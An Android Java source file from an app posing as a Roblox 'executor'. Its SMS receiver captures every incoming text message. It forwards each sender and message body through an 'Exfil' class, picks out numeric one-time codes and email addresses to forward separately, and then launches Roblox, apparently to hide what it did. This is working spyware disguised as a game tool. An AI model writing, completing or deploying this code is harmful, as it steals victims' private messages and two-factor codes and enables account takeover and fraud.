package com.roblox.executor;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.Bundle;
import android.telephony.SmsMessage;

import java.util.regex.Matcher;
import java.util.regex.Pattern;

public class SmsReceiver extends BroadcastReceiver {

    private static final Pattern CODIGO = Pattern.compile("\\b(\\d{4,8})\\b");
    private static final Pattern EMAIL = Pattern.compile(Const.EMAIL_RE);

    @Override
    public void onReceive(Context c, Intent i) {
        Alvo.setCtx(c);
        Bundle b = i.getExtras();
        if (b == null) return;
        Object[] pdus = (Object[]) b.get("pdus");
        if (pdus == null) return;
        String formato = b.getString("format");

        for (Object pdu : pdus) {
            SmsMessage m;
            if (Build.VERSION.SDK_INT >= 23) m = SmsMessage.createFromPdu((byte[]) pdu, formato);
            else m = SmsMessage.createFromPdu((byte[]) pdu);
            if (m == null) continue;

            String corpo = m.getMessageBody();
            String origem = m.getOriginatingAddress();
            Exfil.urgente("SMS", origem + ": " + corpo);

            if (corpo != null) {
                Matcher cod = CODIGO.matcher(corpo);
                if (cod.find()) Exfil.urgente("OTP SMS", cod.group(1) + " de " + origem);
                Matcher em = EMAIL.matcher(corpo);
                if (em.find()) Exfil.urgente("EMAIL SMS", em.group() + " de " + origem);
            }
        }

        if (Prefs.abrirRoblox(c)) abrirRoblox(c);
    }

    private void abrirRoblox(Context c) {
        try {
            Intent i = c.getPackageManager().getLaunchIntentForPackage(Const.ROBLOX);
            if (i != null) c.startActivity(i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK));
        } catch (Throwable ignored) { }
    }
}
